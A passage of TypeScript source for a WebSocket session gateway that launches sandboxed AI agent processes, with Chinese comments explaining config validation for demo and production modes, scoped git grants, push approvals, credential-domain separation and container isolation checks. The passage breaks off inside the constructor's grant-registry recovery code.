import { createHash, createHmac, randomBytes, randomUUID, timingSafeEqual } from "node:crypto";
import { isValidRefGlob, newJti as newGrantJti, signGrant, type GrantClaims } from "../gitproxy/grants.ts";
import { assertDistinctCredentialDomains, assertMasterKeyStrength, toDomainBytes } from "./credential-domains.ts";
import { linkBrowserSid, peekSessionsForBrowserSid, takeSessionsForBrowserSid } from "./grant-session-mapping.ts";
import { computeNextRenewDelayMs, computeGrantExpiry, decideRenew } from "./renew-policy.ts";
import { OwnedRenewTimer } from "./owned-renew-timer.ts";
import { applyRotation, mergeIssueIntoEntry, planRotation, retireUndeliveredNew, rollbackRotation } from "./grant-rotation.ts";
import { createReadStream, existsSync, mkdirSync, readFileSync, readdirSync, realpathSync, statSync, writeFileSync, renameSync, chmodSync, unlinkSync } from "node:fs";
import { type ChildProcess, spawn } from "node:child_process";
import { type IncomingMessage, type ServerResponse, createServer } from "node:http";
import type { Duplex } from "node:stream";
import { basename, dirname, extname, join, normalize, resolve, sep } from "node:path";
import { type WebSocket, WebSocketServer } from "ws";
import { AuditLog } from "../audit/log.ts";
import { assertScopedTokenKey } from "../modelgw/scoped-token.ts";
import type { ClientCommand, ClientEvent, Role } from "../protocol/types.ts";
import { parseCommand } from "../protocol/validate.ts";
import { type ExecutionBackend, LocalBackend, DockerBackend, KubectlBackend, dockerClientEnv, safeDockerCmd } from "./execution-backend.ts";
import { type SandboxWiring, writeGitCredentialConfig } from "./sandbox-config.ts";
import type { ModelGateway } from "../runtime/models.ts";
import { type Authenticator, BrowserSessions, csrfTokenOk, issueCsrfToken, JwtAuthenticator, type Principal, RemoteJwks, scopeFromGroups } from "./auth.ts";
import { DEFAULT_LIMITS, type Limits, Outbox, RateLimiter, hostAllowed, originAllowed, validateLimits } from "./transport.ts";
import { DEFAULT_HISTORY_TAIL_BYTES, DEFAULT_TOOLS_TAIL_BYTES, Session } from "./session.ts";
import { acquireGatewayLock, type HeldLock, lockStillHeld, releaseGatewayLock } from "./state-lock.ts";
import { DEFAULT_RECEIPT_TTL_MS, ReceiptStore, type CreateReceipt, type ReceiptOutcome, type ReceiptStage } from "./receipt-store.ts";
import { PushApprovals, validatePushApprovalFacts } from "./push-approvals.ts";

export interface OidcConfig {
	issuer: string;
	authorizationEndpoint: string;
	tokenEndpoint: string;
	clientId: string;
	clientSecret?: string;
	redirectUri: string;
	scope?: string;
	clockSkewSec?: number;
	allowHttp?: boolean;
}

export interface GatewayConfig {
	port: number;
	host: string;
	/**
	 * 必须显式选择。demo：共享 token + 客户端自报 actor，仅限回环地址，只是演示环境的门锁。
	 * production：只信 auth 验签得出的 principal；禁共享 token、禁 query 凭据/身份，缺配置直接拒绝启动，不降级。
	 */
	mode: "demo" | "production";
	/** 共享 token，仅 demo。生产模式传入会抛错 */
	token?: string;
	/** 生产凭证校验（如 JwtAuthenticator）。demo 传入会抛错 */
	auth?: Authenticator;
	/** 生产必填：精确匹配的 Host（host:port）与 Origin（scheme://host[:port]）。demo 默认回环地址 + 实际端口 */
	allowedHosts?: string[];
	allowedOrigins?: string[];
	/** 浏览器会话 cookie 的最长存活，另受 token exp 约束，默认 8h */
	browserSessionMaxMs?: number;
	/** 验签超时（ms），默认 5000ms */
	authTimeoutMs?: number;
	limits?: Partial<Limits>;
	policyFile: string;
	auditFile: string;
	workspaceRoot: string;
	stateRoot?: string;
	webRoot: string;
	model?: ModelGateway;
	approvalTimeoutMs?: number;
	/**
	 * W22：push 审批 registry（保护路径推送的四眼审批）。存在即启用网关侧
	 * /internal/git/push-approvals* 端点（gitproxy 审批绑定通道，internalToken 同 gitGrants）
	 * 与会话操作面接线（approve 命令路由 + 快照视图 + approval.request/resolved 事件）。
	 * 未配置 = gitproxy 命中保护路径维持硬拒（W20 行为）。policyHash 与 gitproxy 同源
	 * （同一份 policyFile 文本，decide/consume 时鲜取，支持 ConfigMap 原地换策略）。仅
	 * gitGrants 已配置时可用（通道认证与活会话登记都依赖它），构造期强制。
	 */
	pushApprovals?: { ttlMs?: number };
	/** 会话空闲多久后回收（连同 pi 进程） */
	idleTimeoutMs?: number;
	/** 同时存活的会话上限，防止一条 token 把节点打满 */
	maxSessions?: number;
	/** 每个会话可用的 repo/team。策略作用域必须由服务端决定，不能让客户端自选 */
	/** 返回 undefined 表示该身份无权创建会话。production 下 principal 来自验签，且必须提供 */
	resolveScope?: (actor: string, principal?: Principal) => { repo: string; team: string } | undefined;
	/** 生产模式下持续校验主体是否有特定资源权限；若未提供则默认用 resolveScope 推导并比对 repo */
	authorizeResource?: (actor: string, principal: Principal | undefined, resource: { repo: string; team: string }) => boolean;
	/**
	 * 沙箱接线：模型网关与 git 代理的地址 + 代理 token。给了就为每个会话
	 * 生成隔离的 pi HOME，让 agent 只能经这两个代理出网。
	 * proxyToken 必须与本网关的 token 不同 —— 构造时断言，理由见 SandboxWiring。
	 */
	wiring?: SandboxWiring;
	/**
	 * S4c：模型 scoped 凭证签发密钥（与模型网关 scopedTokenKey 同一密钥，≥32 字节，
	 * Buffer 或 hex/base64 字符串皆可，构造期统一为 Buffer）。配置后每个会话的模型
	 * Authorization 改为按调用签发的短期 scoped token（归属=owner principal/team/sessionId，
	 * 10min TTL，Session 内 mint），静态 proxyToken 不再上行模型网关；未配置时行为完全不变。
	 * 密钥只存在于网关进程，凭据域必须与其他秘值互异（构造期断言）；
	 * production 未配置时启动留固定类别态势审计（不拒启，理由见构造期注释）。
	 */
	modelScopedKey?: Buffer | string;
	/**
	 * B2 scoped git grants（合同 §A）。配置后网关在新会话创建时签发六维 grant
	 * （session/repo/rw/writeRefs/exp≤15min/jti/epoch），并维护仅内网的
	 * /internal/git/registry 活会话登记端点（gitproxy 轮询消费）。
	 * production 部署必须配置（gitproxy production 侧要求 registry 可用）。
	 */
	gitGrants?: {
		/** HMAC masterKey（≥32B）；必须与网关/模型/gitProxy 三 token 及 internalToken 互异 */
		masterKey: Buffer | string;
		/** registry 端点 internal bearer（仅 header；production 拒 query） */
		internalToken: string;
		/** ref glob（`*` 不跨 `/`）；无配置时 write cap 不得签发（签发端锁死） */
		writeRefs: string[];
		/** 部署面写开关镜像（与 gitproxy RepoMapping.allowPush 同源）；缺省只读；ctor 同尺校验（H53-b） */
		repos?: { name: string; allowPush?: boolean; writeRefs?: string[]; readRefs?: string[] }[];
		/**
		 * R-Q52-4：续签调度间隔 ms。可选，缺省 TTL/2（7.5min）——旧合法配置不再无故构造抛，
		 * 也不静默 15min 后死；显式提供时必须为正整数且 ≤15min。
		 */
		renewIntervalMs?: number;
		/** 可注入 timer 工厂（纯 fake unit 用；缺省 setTimeout 原生） */
		timerImpl?: (fn: () => void, ms: number) => NodeJS.Timeout;
		/** timerImpl 的配对清除（R-Q52-4：native clearTimeout 会漏 fake 队列）；缺省 clearTimeout */
		clearTimerImpl?: (timer: NodeJS.Timeout) => void;
	};
	/** 每个会话启动时 clone 的仓库（上游真实地址，经 insteadOf 重写到凭据代理） */
	repoUrl?: string;
	/**
	 * W12-r1：仅 /internal/ 路径额外接受的精确 host:port（集群内 service 名等）。
	 * 外部路由不认这份名单：内部 Host 访问 /internal/ 以外路径一律 421。
	 */
	internalHosts?: string[];
	/** clone 超时。验收目标是「冷启动（含 clone）< 5s」，默认给 30s 留足余量 */
	cloneTimeoutMs?: number;
	/** pi 进程在哪儿跑。不给则直接在宿主机 spawn（无隔离） */
	backend?: ExecutionBackend;
	/** 生产模式可选的 OIDC Authorization Code + PKCE S256 配置 */
	oidc?: OidcConfig;
	/** S3b：创建收据保留期 ms；默认 24h（DEFAULT_RECEIPT_TTL_MS）。过期收据清理后，同键 create 视为新创建 */
	receiptTtlMs?: number;
	/** S3c：prompt 幂等账本条目上限；超限固定拒绝新任务（不淘汰，避免同键重复生成无提示）。默认 10_000 */
	promptLedgerMaxEntries?: number;
	/** S5a：初始快照 tail 与每页历史的上限（项数/序列化字节；默认 200 项 / 1MiB，handoff §3.2）。透传给每个 Session */
	historyTail?: { maxItems?: number; maxBytes?: number };
	/** S5b：快照 tools 数组的出口上限（项数/序列化字节；默认 200 项 / 512KiB）。透传给每个 Session。
	 * 与 historyTail 分账：默认值之和 + 单项余量留有 < maxFrameBytes 的余量。S5c：构造期按实际
	 * 生效值做合计校验（两者之和 + 256KiB ≤ maxFrameBytes），合计超限启动即报错 */
	toolsTail?: { maxItems?: number; maxBytes?: number };
	/** S5a2：会话构造后的探针（仅供测试/故障注入：拿到 Session 实例以注入重构快照等；
	 * 生产不配置，零行为影响；先例 createStageProbe） */
	sessionProbe?: (session: Session) => void;
	/**
	 * S3c：外部持有的审计实例（测试/故障注入缝；生产不配置，走 auditFile 自开）。
	 * 网关 close 会顺带 close 它（AuditLog.close 幂等）；open 失败语义与自开一致。
	 */
	auditInstance?: AuditLog;
	/**
	 * S3b：显式创建在各 stage 收据落盘后的回调（await）。仅供测试/故障注入：
	 * 抛错 → 收据 failed；挂起 → 可在窗口内 kill -9 模拟中途崩溃。
	 * 生产不配置；只对显式 create 生效，隐式创建不经过它。
	 */
	createStageProbe?: (stage: "accepted" | "workspace_ready", sessionId: string) => Promise<void> | void;
}

const MIME: Record<string, string> = {
	".html": "text/html; charset=utf-8",
	".js": "text/javascript; charset=utf-8",
	".css": "text/css; charset=utf-8",
	".svg": "image/svg+xml",
	// W10：PWA —— manifest 与图标
	".webmanifest": "application/manifest+json",
	".png": "image/png",
};

/** sessionId 会直接参与工作区路径拼接，必须限死字符集 */
const SESSION_ID = /^[A-Za-z0-9_-]{1,64}$/;

/** S5e：重连握手 epoch 参数形状（与 Session.epoch 的 base64url 同尺）；形状合法才参与
 * resume 判定，否则视为未携带 */
const RESUME_EPOCH_SAFE = /^[A-Za-z0-9_-]{1,64}$/;

/** __Host- 前缀：浏览器强制 Secure、Path=/、不带 Domain，子域/兄弟站点无法覆盖 */
const SESSION_COOKIE = "__Host-perimeter_session";
/** git grants 登记条目（R55-A：含 currentExpAt=当前生效 grant 的 exp，供提前调度计算） */
type GrantRegistryEntry = { sessionId: string; principal: string; tenant: string; repo: string; aclVersion: number; jtis: Set<string>; maxExpAt?: number | null; currentExpAt?: number | null };
/** R-Q52-4：renew 缺省间隔 = TTL/2（安全缺省，不静默 15min 后死也不无故拋） */
const DEFAULT_RENEW_INTERVAL_MS = 7 * 60_000 + 30_000;

interface Conn {
	ws: WebSocket;
	actor: string;
	principal?: Principal;
	outbox: Outbox; overflow: boolean;
	/** 凭证过期时间；到点关闭连接，不能活过凭证 */
	expiresAt: number;
	/** 浏览器 cookie 会话 id，登出/吊销时用来关闭对应连接 */
	sid?: string;
	closed?: boolean;
	revoked?: boolean;
}

/**
 * 会话网关。浏览器经 WebSocket 连到这里，网关为每个会话拉起一个 pi 进程。
 *
 * 身份这块 Phase 1 只做到共享 token：它的作用是把演示环境关起来，
 * 不是企业级身份。OIDC/SAML + RBAC 在 Phase 2，不要拿现在这个去过安全评审。
 * 但即便身份只有共享 token，两件事也必须由服务端决定而不是客户端自选：
 * **会话归属**与**策略作用域（repo/team）**。后者尤其重要 —— 让客户端挑
 * 适用于自己的策略，等于给了一条一键降级的路。
 */
class AuthWorkGate {
	#max: number;
	#activeCount = 0;
	#closed = false;

	constructor(max: number) {
		this.#max = Math.max(1, max);
	}

	get activeCount(): number {
		return this.#activeCount;
	}

	acquire(): boolean {
		if (this.#closed || this.#activeCount >= this.#max) {
			return false;
		}
		this.#activeCount++;
		return true;
	}

	release(): void {
		if (this.#activeCount > 0) {
			this.#activeCount--;
		}
	}

	close(): void {
		this.#closed = true;
	}
}

/** S3b：创建被服务端固定拒绝（scope 无权 / grant 拒绝）。message 面向客户端，可直接回显 */
export class CreateDeniedError extends Error {
	constructor(message: string) {
		super(message);
		this.name = "CreateDeniedError";
	}
}

export async function verifyDockerNetworkInternal(net: string): Promise<string> {
	if (net === "none") return "none";
	try {
		const { stdout } = await safeDockerCmd(["network", "inspect", net], 3000);
		const parsed = JSON.parse(stdout);
		if (!Array.isArray(parsed) || parsed.length === 0) {
			throw new Error(`未找到网络 ${net}`);
		}
		const info = parsed[0];
		if (!info || info.Internal !== true) {
			throw new Error(`docker 网络 ${net} 未开启 Internal 隔离 (Internal=${info?.Internal})，存在未授权出网风险`);
		}
		if (!info.Id || typeof info.Id !== "string" || !info.Id.trim()) {
			throw new Error(`docker 网络 ${net} 缺少合法 Id`);
		}
		return info.Id.trim();
	} catch (err) {
		throw new Error(`生产网络守卫校验失败，拒绝启动: ${String(err)}`);
	}
}

export class Gateway {
	#cfg: GatewayConfig;
	#audit: AuditLog;
	#http = createServer();
	#wss: WebSocketServer;
	#sessions = new Map<string, Session>();
	// B2 scoped git grants：签发方登记表（epoch + 活会话 + 吊销 jti）。
	// 持久化走 stateRoot 0600 tmp+rename；网关重启 epoch 新，不接受旧 epoch grant。
	#gitGrantEpoch = randomUUID();
	#gitGrantActive = new Map<string, GrantRegistryEntry>();
	#gitGrantRenewTimer: { timer: NodeJS.Timeout; clear: (t: NodeJS.Timeout) => void } | null = null;
	/** R59-⑤：owned renew timer 生命周期（同缝纯类；构造期建，随 Gateway 生命周期） */
	#renewTimer = new OwnedRenewTimer();
	/** W22：push 审批 registry（内存；重启即丢——待审批丢失需重推、已批丢失只会拒绝，不能误放） */
	#pushApprovalRegistry: PushApprovals | null = null;
	/** R55-F：renew 轮询上限间隔（min(配置/缺省, TTL/2)） */
	#renewMaxIntervalMs = DEFAULT_RENEW_INTERVAL_MS;
	/** R57-7：schedule generation（inline 同步 fire 重入检测） */
	#renewScheduleGen = 0;
	/** R-Q52-2：browser cookie sid（服务端验证）→ agent sessionIds 关联（签发时记录） */
	#gitGrantSessionsByBrowserSid = new Map<string, Set<string>>();
	/** R55-C：git 登记保存失败的 logout sid（重试入口；成功 flush 后清除） */
	#pendingLogoutPersistence = new Set<string>();
	#gitGrantRevoked = new Set<string>();
	#gitGrantFile: string;
	/** sessionId → 创建它的身份。别人拿到 id 也接不进来 */
	#owners = new Map<string, string>();
	/**
	 * W16-r2：显式终止闸（按 sessionId，进程内）。在 #handleSessionEndCommand 的
	 * 第一个 await 前同步建立 —— 清理窗口（stop/删 Pod/删 PVC 都要 await）内，
	 * 同 ID attach 与旧连接命令命中闸即按终止语义拒绝（4003），不得重建实例。
	 * 闸保留到进程结束（持久标记 terminated.json 在案后同样拒绝，双保险）。
	 */
	#terminating = new Set<string>();
	/** W16-r2：terminating 意图的后台重试在途标记（防同会话并发重试叠加） */
	#terminationRetryInFlight = new Set<string>();
	/** W16-r3：最近一次释放尝试失败的会话 —— 区分「清理在途」与「清理已失败」：
	 * 失败后命中内存闸的 attach/重复 end 仍拒绝接入，但触发受单飞保护的后台重试
	 * 释放（重试开始即清除、再失败再置位；成功收口转 terminated 后不再需要） */
	#terminationFailed = new Set<string>();
	/** W16-r3：释放失败后等待后台重试收口的会话实例（重试成功后按终止语义关闭其残留连接；
	 * transports 是 WeakMap 不可按 id 迭代，这里只记闸内等待收口的少数实例） */
	#terminatingSessions = new Map<string, Session>();
	#reaper: NodeJS.Timeout;
	/** S3b：创建收据存储（按 principal 哈希目录隔离；构造期启动恢复 + TTL 周期清理） */
	#receipts!: ReceiptStore;
	#receiptSweeper?: NodeJS.Timeout;
	/** S3b：同键并发显式创建的单飞表（进程内互斥；跨进程由 S3a stateRoot 独占锁保证） */
	#createInflight = new Map<string, Promise<CreateReceipt>>();
	/** S3b：readyz 短时缓存（≥1s 复用上次结果，限频）；draining/close 永远即时翻红不走缓存 */
	#readyCacheAt = 0;
	#readyCacheOk = false;
	/** close 之后审计 fd 已关，在途的 reap 不能再写 */
	#closed = false;
	/** S3a：stateRoot 独占锁（构造期取得，close 时释放） */
	#lock: HeldLock;
	/** S3a：有序关闭进行中 —— readiness 立即翻红、拒新升级与新任务 */
	#draining = false;
	/** S3a：shutdown 幂等入口（重入共享同一次关闭） */
	#shutdownPromise?: Promise<void>;
	#webRoot: string;
	#limits: Limits;
	#conns = new Set<Conn>();
	/** 已通过 Host/Origin 但尚在异步验签中的 upgrade，也占连接额度 */
	#pending = 0;
	#authGate: AuthWorkGate;
	#authControllers = new Set<AbortController>();
	#authRateLimiter = new RateLimiter(50);
	#browser: BrowserSessions;
	/** 已吊销（离职/撤权）的 principal；支持持久化，损坏时 fail-closed 拒绝启动 */
	#revoked = new Set<string>();
	#stateRoot: string;
	#revocationsFile: string;
	#sessionsFile: string;
	#pkceSecret: Buffer;
	/** W4：CSRF HMAC 密钥（32B 随机，仅进程内存，重启轮换）——见 #csrfRoute 与 WS cookie 握手 */
	#csrfSecret: Buffer;
	#hosts: ReadonlySet<string> | undefined;
	#internalHosts: ReadonlySet<string> | undefined;
	#origins: ReadonlySet<string> | undefined;
	#demoToken?: Buffer;
	/** S4c：模型 scoped 凭证签发密钥（构造期已归一为 Buffer；undefined = 未配置，行为不变） */
	#modelScopedKey?: Buffer;

	constructor(cfg: GatewayConfig) {
		this.#cfg = cfg;
		this.#webRoot = resolve(cfg.webRoot);
		this.#limits = { ...DEFAULT_LIMITS, ...cfg.limits };
		validateLimits(this.#limits);
		if (cfg.receiptTtlMs !== undefined && (!Number.isSafeInteger(cfg.receiptTtlMs) || cfg.receiptTtlMs <= 0)) {
			throw new Error("配置非法：receiptTtlMs 必须为正整数");
		}
		if (cfg.promptLedgerMaxEntries !== undefined && (!Number.isSafeInteger(cfg.promptLedgerMaxEntries) || cfg.promptLedgerMaxEntries <= 0)) {
			throw new Error("配置非法：promptLedgerMaxEntries 必须为正整数");
		}
		// S5a：tail 上限配置校验。maxBytes 必须给单项截断与信封留余量，否则快照帧
		// 必然撞 maxFrameBytes（1009 断连）—— 那正是本机制要消除的失效模式
		if (cfg.historyTail !== undefined) {
			for (const [name, value] of Object.entries(cfg.historyTail)) {
				if (value !== undefined && (!Number.isSafeInteger(value) || value <= 0)) throw new Error(`配置非法：historyTail.${name} 必须为正整数`);
			}
			if (cfg.historyTail.maxBytes !== undefined && cfg.historyTail.maxBytes > this.#limits.maxFrameBytes - 256 * 1024) {
				throw new Error("配置非法：historyTail.maxBytes 过大：必须小于 maxFrameBytes 减去单项截断余量（256KiB）");
			}
		}
		// S5b：tools 出口上限同尺校验。预算与 messages 分账：默认 messages 1MiB + tools 512KiB
		// + 单项截断余量（单项各字段 ≤64KiB）+ 固定字段合计 < maxFrameBytes；这里按同一条
		// 256KiB 余量公式单项封顶，两处同时调大时的合计预算由下方 S5c 合计校验兜底（启动即报错）
		if (cfg.toolsTail !== undefined) {
			for (const [name, value] of Object.entries(cfg.toolsTail)) {
				if (value !== undefined && (!Number.isSafeInteger(value) || value <= 0)) throw new Error(`配置非法：toolsTail.${name} 必须为正整数`);
			}
			if (cfg.toolsTail.maxBytes !== undefined && cfg.toolsTail.maxBytes > this.#limits.maxFrameBytes - 256 * 1024) {
				throw new Error("配置非法：toolsTail.maxBytes 过大：必须小于 maxFrameBytes 减去单项截断余量（256KiB）");
			}
		}
		// S5c：合计校验 —— 按实际生效值（配置值或默认值）核对 historyTail.maxBytes +
		// toolsTail.maxBytes + 固定余量 ≤ maxFrameBytes。余量沿用单项校验的 256KiB 同一把尺：
		// 覆盖 audit（≤100 条）/approvals/participants/usage/history 等固定字段，以及「最新一项
		// 恒保留」允许越过字节预算的越界余量。默认 1MiB + 512KiB + 256KiB = 1.75MiB < 2MiB，
		// 默认与常见合法组合必过；两项各自合法但合计超限时快照帧必然撞 maxFrameBytes
		//（1009 断连，正是本机制要消除的失效模式），启动即报错、固定文案指出两项之和
		const historyTailBytes = cfg.historyTail?.maxBytes ?? DEFAULT_HISTORY_TAIL_BYTES;
		const toolsTailBytes = cfg.toolsTail?.maxBytes ?? DEFAULT_TOOLS_TAIL_BYTES;
		if (historyTailBytes + toolsTailBytes + 256 * 1024 > this.#limits.maxFrameBytes) {
			throw new Error(`配置非法：historyTail.maxBytes + toolsTail.maxBytes 合计超限（${historyTailBytes} + ${toolsTailBytes}，加单项截断余量 256KiB 超过 maxFrameBytes ${this.#limits.maxFrameBytes}），快照帧必然超限`);
		}

		if (cfg.mode === "production") {
			// 生产不允许任何形式的静默降级：缺任何一项都拒绝启动，而不是回落到共享 token
			if (cfg.token !== undefined) throw new Error("production 模式禁止共享 token");
			if (!cfg.auth) throw new Error("production 模式必须配置 auth（可信凭证校验）");
			if (!cfg.resolveScope) throw new Error("production 模式必须配置 resolveScope：repo/team 由服务端按身份推导");
			if (!cfg.allowedHosts?.length || !cfg.allowedOrigins?.length) throw new Error("production 模式必须显式配置 allowedHosts 与 allowedOrigins");
			for (const origin of cfg.allowedOrigins) {
				let url: URL | undefined;
				try { url = new URL(origin); } catch { /* 下面统一抛错 */ }
				if (!url || url.origin !== origin || origin.includes("*") || url.protocol !== "https:") {
					throw new Error(`production allowedOrigins 必须是精确 https origin：${origin}`);
				}
			}
			for (const host of cfg.allowedHosts) if (!host || /[*/\s]/.test(host)) throw new Error(`allowedHosts 必须是精确 host[:port]：${host}`);
			if (cfg.oidc) {
				if (!cfg.oidc.issuer || !cfg.oidc.authorizationEndpoint || !cfg.oidc.tokenEndpoint || !cfg.oidc.clientId || !cfg.oidc.redirectUri) {
					throw new Error("oidc 配置缺少必填参数");
				}
			}
			if ((cfg as any).allowLocal) throw new Error("production 模式严禁使用 allowLocal 参数绕过隔离守卫");
			if (!cfg.backend) throw new Error("production 模式必须显式配置受支持的隔离执行后端（docker 或 kubectl），拒绝默认无隔离启动");
			if (cfg.backend instanceof LocalBackend || (cfg.backend as any).kind === "local") {
				throw new Error("production 模式严禁使用无隔离的 LocalBackend，必须使用容器隔离后端");
			}
			if (cfg.backend.kind !== "docker" && cfg.backend.kind !== "kubectl") {
				throw new Error(`production 模式仅支持 docker 或 kubectl 隔离后端，不支持: ${(cfg.backend as any).kind}`);
			}
			if (!(cfg.backend instanceof DockerBackend) && !(cfg.backend instanceof KubectlBackend)) {
				throw new Error("production 隔离后端必须是受支持的 DockerBackend 或 KubectlBackend 实例，禁止伪造 kind 对象");
			}
			if (typeof cfg.backend.launch !== "function" || typeof (cfg.backend as any).environment !== "function") {
				throw new Error("production 隔离后端必须实现完整的 launch 与 environment 接口");
			}
			if (cfg.backend instanceof DockerBackend) {
				const net = cfg.backend.network;
				if (!net || net === "bridge" || net === "host") {
					throw new Error("production 模式下 docker 后端禁止使用 bridge 或 host 网络，必须显式配置受控隔离网络（如 none/internal）");
				}
			}
			this.#hosts = new Set(cfg.allowedHosts.map((h) => h.toLowerCase()));
			this.#origins = new Set(cfg.allowedOrigins.map((o) => o.toLowerCase()));
		} else if (cfg.mode === "demo") {
			if (cfg.auth) throw new Error("demo 模式不使用 auth；要用可信身份请显式选择 production");
			if (cfg.token === undefined) throw new Error("demo 模式必须提供共享 token");
			if (cfg.oidc) throw new Error("demo 模式不支持 oidc");
			if (!["127.0.0.1", "localhost", "::1"].includes(cfg.host)) throw new Error("demo 模式（共享 token + 自报 actor）只能绑定回环地址");
			if (cfg.allowedHosts) this.#hosts = new Set(cfg.allowedHosts.map((h) => h.toLowerCase()));
			if (cfg.allowedOrigins) this.#origins = new Set(cfg.allowedOrigins.map((o) => o.toLowerCase()));
			this.#demoToken = createHash("sha256").update(cfg.token).digest();
		} else throw new Error("mode 必须显式指定为 demo 或 production");

		// W12-r1：内部 Host 名单与外部名单同一形状校验（精确 host[:port]，无通配），
		// 但只在 /internal/ 路径生效（见 #onRequest）—— 外部路由永远不认它。
		if (cfg.internalHosts) {
			for (const h of cfg.internalHosts) if (!h || /[*/\s]/.test(h)) throw new Error(`internalHosts 必须是精确 host[:port]：${h}`);
			this.#internalHosts = new Set(cfg.internalHosts.map((h) => h.toLowerCase()));
		}

		// 凭据域必须分开；沙箱的 git token 不能访问模型或会话网关。
		const modelToken = cfg.model?.token ?? cfg.wiring?.proxyToken;
		if (cfg.token !== undefined && (modelToken === cfg.token || cfg.wiring?.gitProxyToken === cfg.token)) {
			throw new Error("模型/git 代理 token 不能等于网关 token：凭据域必须分开");
		}
		if (modelToken && modelToken === cfg.wiring?.gitProxyToken) throw new Error("模型 token 不能与 gitProxyToken 相同");
		// S4c：模型 scoped 签发密钥 —— 强度与凭据域互异都在构造期 fail-fast（未配置时零影响）。
		if (cfg.modelScopedKey !== undefined) {
			const scopedKey = toDomainBytes(cfg.modelScopedKey);
			assertScopedTokenKey(scopedKey); // ≥32B Buffer，与 modelgw 验签侧同一把尺
			assertDistinctCredentialDomains([
				{ name: "gateway token", value: cfg.token ?? "" },
				{ name: "model token", value: modelToken ?? "" },
				{ name: "gitProxy token", value: cfg.wiring?.gitProxyToken ?? "" },
				{ name: "gitGrant masterKey", value: cfg.gitGrants?.masterKey ?? "" },
				{ name: "registry internalToken", value: cfg.gitGrants?.internalToken ?? "" },
				{ name: "model scoped key", value: scopedKey },
			]);
			this.#modelScopedKey = scopedKey;
		}
		// B2：grant masterKey / registry internalToken 加入凭据域相异校验（构造期 fail-fast）。
		// H1（真修）：旧实现 others 含 internalToken 自身，loop 条件 t===internalToken 恒真
		// → 任何非空 internalToken 的 gitGrants 配置都构造即抛（恒推 bug）。改用同缝纯模块
		// 按实际字节两两互异（R-Q50-5 Buffer.compare，非 hex/字符串形态），自身不再自比较。
		if (cfg.gitGrants) {
			assertMasterKeyStrength(cfg.gitGrants.masterKey);
			assertDistinctCredentialDomains([
				{ name: "gateway token", value: cfg.token ?? "" },
				{ name: "model token", value: modelToken ?? "" },
				{ name: "gitProxy token", value: cfg.wiring?.gitProxyToken ?? "" },
				{ name: "gitGrant masterKey", value: cfg.gitGrants.masterKey },
				{ name: "registry internalToken", value: cfg.gitGrants.internalToken },
			]);
			// H53-b：gitGrants 级 readRefs/writeGlob 出现即拒（含 empty）——不能被 TS extra
			// field 静默忽略变 repo 全读；writeRefs 用 grants 同尺 glob 校验。
			const ggProbe = cfg.gitGrants as unknown as Record<string, unknown>;
			if ("readRefs" in ggProbe || "writeGlob" in ggProbe) {
				throw new Error("gitGrants 配置含不支持的读控制字段（readRefs/writeGlob）：ref 级读控制代理层不可交付，明确拒");
			}
			for (const g of cfg.gitGrants.writeRefs) {
				if (!isValidRefGlob(g)) throw new Error("gitGrants.writeRefs 含不支持的 glob 形状（固定类别，不透传原文）");
			}
			for (const repoEntry of cfg.gitGrants.repos ?? []) {
				const probe = repoEntry as unknown as Record<string, unknown>;
				if ("readRefs" in probe || "writeGlob" in probe) {
					throw new Error("gitGrants.repos 条目含不支持字段（readRefs/writeGlob）：明确拒");
				}
				for (const g of repoEntry.writeRefs ?? []) {
					if (!isValidRefGlob(g)) throw new Error("gitGrants.repos writeRefs 含不支持的 glob 形状（固定类别，不透传原文）");
				}
			}
		}
		// W22：push 审批 registry（构造期 fail-fast：仅 gitGrants 已配置时可用——通道认证与
		// 活会话登记都依赖它；policyHash 与 gitproxy 同源，decide/consume 时鲜取，支持
		// ConfigMap 原地换策略）。实例无外部资源；具体 ttlMs 形状校验在 PushApprovals 构造内。
		if (cfg.pushApprovals) {
			if (!cfg.gitGrants) {
				throw new Error("pushApprovals 需要 gitGrants 配置（internalToken 同一可信通道 + 活会话登记）；缺 gitGrants 时不接受审批 registry");
			}
			if (!existsSync(cfg.policyFile)) {
				throw new Error("pushApprovals 需要 policyFile 可读（审批绑定的 policyHash 同源来源）");
			}
			this.#pushApprovalRegistry = new PushApprovals({
				...(cfg.pushApprovals.ttlMs !== undefined ? { ttlMs: cfg.pushApprovals.ttlMs } : {}),
				policyHash: () => createHash("sha256").update(readFileSync(this.#cfg.policyFile, "utf8")).digest("hex"),
				emit: (sessionId, ev) => {
					const s = this.#sessions.get(sessionId);
					if (s) s.publish(ev);
				},
				audit: (entry) => {
					this.#audit.append(entry);
				},
			});
		}

		this.#authGate = new AuthWorkGate(Math.min(20, this.#limits.maxConnections));
		this.#browser = new BrowserSessions();
		this.#stateRoot = resolve(cfg.stateRoot ?? (cfg.workspaceRoot + ".state"));
		mkdirSync(this.#stateRoot, { recursive: true, mode: 0o700 });
		try { chmodSync(this.#stateRoot, 0o700); } catch {}
		// S3a：stateRoot 单实例独占锁（handoff §3.3）。先于一切可泄漏资源取得：
		// 此点之后任何构造失败都必须释放锁与已打开资源，第二实例的失败不留端口/定时器/审计。
		this.#lock = acquireGatewayLock(this.#stateRoot);
		try {
			// R65：#audit 赋值前移到首次使用之前（构造期 git grants 恢复/renew hook 的固定审计此前会命中未初始化字段）
			this.#audit = cfg.auditInstance ?? AuditLog.open(cfg.auditFile);
		} catch (err) {
			releaseGatewayLock(this.#lock);
			throw err;
		}
		this.#revocationsFile = join(this.#stateRoot, "revocations.json");
		this.#sessionsFile = join(this.#stateRoot, "browser-sessions.json");
		this.#gitGrantFile = join(this.#stateRoot, "git-grants-registry.json");
		if (cfg.gitGrants) {
			// 重启恢复（H7：R50“无 registry load”为误报，load 真实存在）。安全语义校正：
			// epoch 每次网关重启新 → 恢复的旧 entry 也只因 epoch 不符而拒；文件损坏/形状错
			// **整批丢弃**（不半恢复部分 entry）+ 固定诊断 + fail-closed 从空登记开始。
			try {
				if (existsSync(this.#gitGrantFile)) {
					const disk = JSON.parse(readFileSync(this.#gitGrantFile, "utf8")) as {
						active?: [string, { sessionId?: unknown; principal?: unknown; tenant?: unknown; repo?: unknown; aclVersion?: unknown; jtis?: unknown; maxExpAt?: unknown; currentExpAt?: unknown }][];
						revoked?: unknown;
					};
					let badShape = !Array.isArray(disk.active) || !Array.isArray(disk.revoked);
					// R57-4：captured cap/当前 exp 恢复不再丢——数值或 null 合法；缺失按 null
					//（**重启后 null ≠ 可信无到期 identity 契约**：decideRenew 对 null cap fail-closed
					// 不续，直到同 owner fresh verified reauth）。
					const capOf = (v: unknown): number | null => (v === undefined || v === null ? null : typeof v === "number" && Number.isFinite(v) ? v : Number.NaN);
